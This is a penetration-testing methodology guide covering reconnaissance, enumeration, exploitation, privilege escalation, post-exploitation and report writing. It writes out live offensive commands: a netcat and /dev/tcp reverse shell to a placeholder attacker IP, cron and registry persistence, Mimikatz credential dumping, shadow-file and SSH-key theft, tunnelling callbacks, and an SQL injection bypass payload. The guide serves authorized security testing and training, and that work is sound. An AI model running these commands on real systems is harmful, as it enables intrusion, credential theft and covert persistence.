# Master Penetration Testing Methodology

> A systematic approach to penetration testing, from initial reconnaissance through reporting. Methodology separates professionals from amateurs — it ensures nothing is missed and findings are reproducible.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
2. [Enumeration](#2-enumeration)
3. [Exploitation](#3-exploitation)
4. [Privilege Escalation](#4-privilege-escalation)
5. [Post-Exploitation](#5-post-exploitation)
6. [Report Writing](#6-report-writing)

---

## 1. Reconnaissance

**Objective:** Gather as much information about the target as possible before engaging directly. The more you know before you touch the target, the more efficient your active testing will be.

### 1.1 Passive Reconnaissance

Passive recon gathers information *without* directly interacting with the target. The target should have no indication that you are gathering intelligence.

| Technique | Tools | Purpose |
|-----------|-------|---------|
| DNS enumeration | `dig`, `host`, `dnsrecon`, `dnsextractor` | Map DNS records, find subdomains |
| WHOIS lookup | `whois`, DomainTools | Identify registrant, nameservers, dates |
| Google dorking | Google search operators | Find exposed files, admin pages, errors |
| Shodan/Censys | shodan.io, censys.io | Discover exposed services, banners |
| OSINT | `theHarvester`, `maltego`, `spiderfoot` | Email harvesting, social media, relationships |
| Wayback Machine | web.archive.org | Find historical versions of websites |
| Certificate Transparency | crt.sh | Discover subdomains from SSL certs |
| Code repositories | GitHub search | Find leaked credentials, infrastructure code |

**Key Commands:**
```bash
# DNS enumeration
dig ANY target.com @8.8.8.8
dnsrecon -d target.com -t std
dnsrecon -d target.com -t brt -D /usr/share/wordlists/dnsrecon/namelist.txt

# WHOIS
whois target.com

# Google dorks
site:target.com filetype:pdf
site:target.com inurl:admin
site:target.com intitle:"index of"
site:target.com "password" filetype:log

# Certificate transparency
curl -s https://crt.sh/?q=%25.target.com&output=json | jq -r '.[].name_value' | sort -u

# TheHarvester
theHarvester -d target.com -b google,bing,linkedin -l 500

# Shodan (CLI)
shodan search "hostname:target.com"
shodan host <IP>
```

**Why this matters:** Passive recon can reveal infrastructure details, employee information, and even credentials without alerting the target. In a real engagement, this phase can last days or weeks.

### 1.2 Active Reconnaissance

Active recon involves directly interacting with the target. This is where your presence becomes detectable.

**Port Scanning:**
```bash
# Initial quick scan — top 1000 ports
nmap -sC -sV -oA initial_scan target

# Full port scan — all 65535 ports (run in background)
nmap -p- -sV -oA full_scan target

# UDP scan — top 20 UDP ports
nmap -sU --top-ports 20 -sV -oA udp_scan target

# Aggressive scan with scripts
nmap -sC -sV -A -p- -oA aggressive_scan target

# Speed-optimized scan
nmap -sS -sV -T4 --min-rate 1000 -p- -oA fast_scan target
```

**Why scan all ports?** Many administrators run services on non-standard ports hoping for "security through obscurity." A full port scan ensures you don't miss MySQL on 3307, SSH on 2222, or a development web server on 8080.

**Service-Specific Enumeration (during recon):**
```bash
# SMB — check for null sessions and shares
smbclient -L //target -N
enum4linux -a target

# NFS — check for mountable shares
showmount -e target

# SNMP — community string brute force
onesixtyone -c /usr/share/wordlists/snmp.txt target
snmpwalk -v2c -c public target

# DNS — zone transfer attempt
dig axfr target.com @<nameserver>
```

---

## 2. Enumeration

**Objective:** Deeply analyze each discovered service to identify specific versions, configurations, and vulnerabilities. Enumeration is the most critical phase — the quality of your exploitation depends entirely on the quality of your enumeration.

**The Rule:** Enumeration is never complete. When stuck, enumerate more. When you think you've enumerated everything, enumerate again from a different angle.

### 2.1 Web Application Enumeration

```bash
# Technology detection
whatweb http://target
wappalyzer  # Browser extension

# Directory brute forcing
gobuster dir -u http://target -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak,old -t 50
ffuf -u http://target/FUZZ -w /usr/share/wordlists/dirb/common.txt -e .php,.txt,.html,.bak

# Virtual host discovery
ffuf -u http://target -H "Host: FUZZ.target" -w /usr/share/wordlists/amass/subdomains-top1mil-5000.txt

# Subdirectory with extensions
gobuster dir -u http://target/uploads/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,jpg,png

# Nikto — web vulnerability scanner
nikto -h http://target
```

**Why enumerate directories?** Hidden directories often contain admin panels, backup files, configuration files, and upload functionality that can lead to code execution.

### 2.2 Service Enumeration by Port

| Port | Service | Enumeration Steps |
|------|---------|-------------------|
| 21 | FTP | Anonymous login, version-specific exploits, check for read/write access |
| 22 | SSH | Version, banner, username enumeration (if vulnerable) |
| 25 | SMTP | VRFY/EXPN user enumeration, open relay, version |
| 53 | DNS | Zone transfer, subdomain enumeration, DNS cache snooping |
| 80/443 | HTTP | Full web enumeration (see above), robots.txt, sitemap.xml |
| 110 | POP3 | Banner grab, version, check for cleartext credentials |
| 139/445 | SMB | Null sessions, share enumeration, user enumeration, version |
| 1433 | MSSQL | Default credentials, version, `xp_cmdshell` |
| 3306 | MySQL | Default credentials, version, accessible databases |
| 3389 | RDP | BlueKeep check, credential stuffing |
| 5432 | PostgreSQL | Default credentials, version, `COPY` command exploitation |
| 5900 | VNC | Default credentials, version, weak auth |
| 8080 | HTTP Proxy | Web app on alternate port, manager interfaces |

### 2.3 CMS Enumeration

```bash
# WordPress
wpscan --url http://target --enumerate u,ap,at,vp,vt
wpscan --url http://target --passwords /usr/share/wordlists/rockyou.txt --usernames admin

# Joomla
joomscan -u http://target

# Drupal
droopescan scan drupal -u http://target

# General CMS detection
whatweb http://target
```

---

## 3. Exploitation

**Objective:** Gain initial access to the target system by exploiting identified vulnerabilities. Always prefer the lowest-noise, most reliable exploit.

### 3.1 Exploit Discovery

```bash
# Search for public exploits
searchsploit <service> <version>
searchsploit -x <exploit_id>  # Examine exploit code

# Check Exploit-DB online
# https://www.exploit-db.com/

# Check GitHub for PoCs
# Search: "<service> <version> exploit poc"

# Metasploit search
msfconsole
msf> search <service> <version>
```

### 3.2 Web Exploitation

Common web vulnerabilities and their exploitation:

| Vulnerability | Detection | Exploitation |
|---------------|-----------|--------------|
| SQL Injection | `'` or `"` in input fields | `sqlmap -u "http://target/page?id=1" --dbs` |
| XSS | `<script>alert(1)</script>` in input fields | Cookie stealing, keylogging, CSRF |
| Command Injection | `; whoami` in input fields | Reverse shell via command injection |
| File Upload | Upload PHP/JSP file | Webshell upload → code execution |
| LFI/RFI | `../../../etc/passwd` in parameters | PHP wrappers, log poisoning |
| SSRF | Internal URLs in parameters | Access internal services, metadata endpoints |
| Deserialization | Untrusted data in cookies/params | Chain gadgets for RCE |
| IDOR | Change ID in URL parameters | Access other users' data |

### 3.3 Getting a Shell

Once you identify an exploitation path, the goal is to get a stable shell:

```bash
# Reverse shell via Netcat
# Attacker (listen):
nc -lvnp 4444

# Target (connect back):
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <attacker_ip> 4444 > /tmp/f

# Upgrade to interactive shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z, stty raw -echo; fg, export TERM=xterm

# Or use script for pty
script /dev/null -c bash
```

**Why upgrade your shell?** A raw Netcat shell lacks job control, arrow key support, tab completion, and SU capability. An interactive shell makes post-exploitation significantly easier.

### 3.4 Metasploit Framework

```bash
msfconsole
msf> search <service>

# Standard workflow
msf> use exploit/<path>
msf> set RHOSTS <target>
msf> set LHOST <attacker_ip>
msf> set PAYLOAD <payload>
msf> check        # Verify vulnerability before exploiting
msf> exploit      # Or 'run'
```

---

## 4. Privilege Escalation

**Objective:** Escalate from the initial low-privilege shell to root (Linux) or SYSTEM/Administrator (Windows). Detailed guides:
- [Linux Privilege Escalation](priv-esc-linux.md)
- [Windows Privilege Escalation](priv-esc-windows.md)

### 4.1 Linux Privilege Escalation — Quick Reference

```bash
# Run automated enumeration
linpeas.sh

# Manual checks (always do these even with automated tools)
whoami && id
sudo -l                          # Check sudo permissions
find / -perm -4000 2>/dev/null   # SUID binaries
find / -perm -2000 2>/dev/null   # SGID binaries
getcap -r / 2>/dev/null          # Capabilities
cat /etc/crontab                  # Cron jobs
ls -la /etc/passwd               # Writable passwd?
ss -tlnp                         # Listening services
find / -writable -type d 2>/dev/null  # World-writable dirs
```

### 4.2 Windows Privilege Escalation — Quick Reference

```cmd
:: Run automated enumeration
winpeas.exe

:: Manual checks
whoami /all
whoami /priv
systeminfo
net user
net localgroup administrators
schtasks /query /fo LIST /v
wmic service list config
:: Check unquoted service paths, weak service permissions, DLL hijacking
```

---

## 5. Post-Exploitation

**Objective:** After gaining privileged access, gather additional data, maintain persistence, and pivot to other systems — simulating what a real attacker would do.

### 5.1 Information Gathering

```bash
# Linux — hunt for sensitive data
find / -name "*.conf" -o -name "*.cfg" -o -name "*.ini" 2>/dev/null
find / -name "*password*" -o -name "*cred*" -o -name "*.key" 2>/dev/null
grep -r "password" /etc/ 2>/dev/null
cat /etc/shadow                  # If readable, crack hashes
history                          # Bash history
cat ~/.bash_history
cat ~/.ssh/id_rsa               # SSH keys
```

```cmd
:: Windows — hunt for sensitive data
dir /s /b C:\*password*.*
dir /s /b C:\*cred*.*
type C:\Users\%USERNAME%\AppData\Local\Microsoft\Credentials\*
```

### 5.2 Credential Harvesting

```bash
# Linux
cat /etc/shadow                  # Dump password hashes
find / -name ".htpasswd" 2>/dev/null
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt  # SHA-512

# Windows — Mimikatz
mimikatz.exe
privilege::debug
sekurlsa::logonpasswords        # Dump cleartext passwords and hashes
lsadump::sam                     # Dump SAM database
lsadump::dcsync /domain:corp.local /user:Administrator  # DC sync attack
```

### 5.3 Pivoting

```bash
# SSH tunneling — local port forward
ssh -L 8080:<internal_ip>:80 user@pivot_host

# SSH tunneling — dynamic (SOCKS proxy)
ssh -D 9050 user@pivot_host
# Then configure proxychains
proxychains nmap -sT -Pn <internal_network>

# Chisel — TCP tunnel
# Attacker:
chisel server --reverse -p 8000
# Target:
chisel client <attacker_ip>:8000 R:8080:<internal_ip>:80

# Ligolo-ng — tunneling and pivoting
# Attacker:
./proxy -selfcert
# Target:
./agent -connect <attacker_ip>:11601 -ignore-cert
```

### 5.4 Persistence (Lab Environments Only)

```bash
# Linux
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'" | crontab -
ssh-keygen -t rsa && echo "<pub_key>" >> ~/.ssh/authorized_keys

# Windows
schtasks /create /tn "Updater" /tr "C:\shell.exe" /sc minute /mo 1
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run /v "Updater" /t REG_SZ /d "C:\shell.exe"
```

---

## 6. Report Writing

**Objective:** Communicate findings effectively to stakeholders. A penetration test is only as valuable as the report that documents it.

### 6.1 Report Structure

```
1. Executive Summary
   - High-level overview for non-technical stakeholders
   - Risk rating (Critical/High/Medium/Low/Informational)
   - Key findings summary
   - Business impact

2. Scope and Methodology
   - Targets in scope
   - Testing methodology used
   - Timeframe
   - Limitations

3. Findings
   For each finding:
   - Title and severity (CVSS score if applicable)
   - Description of the vulnerability
   - Affected component
   - Steps to reproduce (detailed)
   - Evidence (screenshots, command output)
   - Impact analysis
   - Remediation recommendations

4. Appendices
   - Full scan results
   - Tool output
   - Exploit code used
```

### 6.2 Writing Quality Findings

A good finding answers three questions:
1. **What** is the vulnerability?
2. **So what?** What is the business impact?
3. **Now what?** How do we fix it?

**Bad finding:**
> "SQL injection found on login page."

**Good finding:**
> **SQL Injection in Authentication Endpoint**
>
> **Severity:** Critical
>
> **Description:** The login endpoint at `/api/auth/login` is vulnerable to SQL injection via the `username` parameter. An unauthenticated attacker can extract the entire user database, including password hashes, by injecting SQL payloads.
>
> **Steps to Reproduce:**
> 1. Navigate to `https://target.com/api/auth/login`
> 2. Submit: `username=admin' OR '1'='1'--&password=anything`
> 3. Observe authentication bypass
> 4. Use `sqlmap -u "https://target.com/api/auth/login" --data="username=admin&password=test" --dbs` to enumerate databases
>
> **Impact:** Complete compromise of the user database. An attacker could extract all credentials, personal data, and potentially achieve code execution via `INTO OUTFILE` or `xp_cmdshell`.
>
> **Remediation:** Use parameterized queries (prepared statements) for all database interactions. Implement input validation. Apply the principle of least privilege to the database account used by the application.

### 6.3 Severity Rating

| Rating | Description | Example |
|--------|-------------|---------|
| Critical | Immediate, severe impact; remote code execution without auth | Unauthenticated RCE, SQL injection with data exfil |
| High | Significant impact; requires some access or user interaction | Authenticated RCE, privilege escalation |
| Medium | Moderate impact; limited scope | Reflected XSS, information disclosure |
| Low | Minimal impact; informational | Verbose error messages, missing headers |
| Informational | No direct security impact | Best practice recommendations |

---

## Key Principles

1. **Methodology over tools** — Tools change, methodology endures. Understand *why* you're running a tool, not just *how*.
2. **Enumeration is king** — The majority of your time should be spent enumerating. Every exploit starts with proper enumeration.
3. **Think like an attacker** — Always consider the easiest path. Attackers take the path of least resistance.
4. **Document everything** — You'll need to reproduce your steps and write a report. Take notes as you go.
5. **Verify before exploiting** — Use `check` in Metasploit, or manually verify a vulnerability exists before firing an exploit.
6. **Minimize noise** — Use targeted scans and quiet techniques when stealth matters.
7. **Clean up** — Remove shells, scripts, and tools you've placed on the target. Leave no trace.
8. **Stay within scope** — Never test outside the agreed scope. This is both ethical and legal.
